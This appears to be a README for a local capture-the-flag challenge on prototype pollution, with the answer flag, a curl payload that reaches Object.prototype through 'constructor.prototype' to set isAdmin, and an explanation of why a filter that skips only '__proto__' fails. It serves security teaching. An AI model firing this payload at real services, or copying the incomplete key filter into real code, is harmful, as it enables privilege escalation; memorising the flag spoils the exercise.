# Parameter Type Confusion (Prototype Pollution) — Medium

**Category:** 07-api
**Flag:** `FLAG{proto_pollution_medium_ok}`

## Objective

`__proto__` is skipped now. There's more than one path to the same
shared prototype.

## Run

```bash
./run.sh   # port 15502
```

## Curl

```bash
curl -s -X POST http://localhost:15502/api/settings \
  -H 'Content-Type: application/json' \
  -d '{"constructor":{"prototype":{"isAdmin":true}}}'

curl -s http://localhost:15502/api/admin/check
```

## The Bug

```js
if (key === '__proto__') continue;   // 🚨 only one of several paths to the same place
```

Every plain object inherits `constructor`, pointing at the real
`Object` function — and `Object.prototype` is reachable right through
it: `obj.constructor.prototype === Object.prototype`. A filter that
only recognizes the most famous path leaves every other one open.
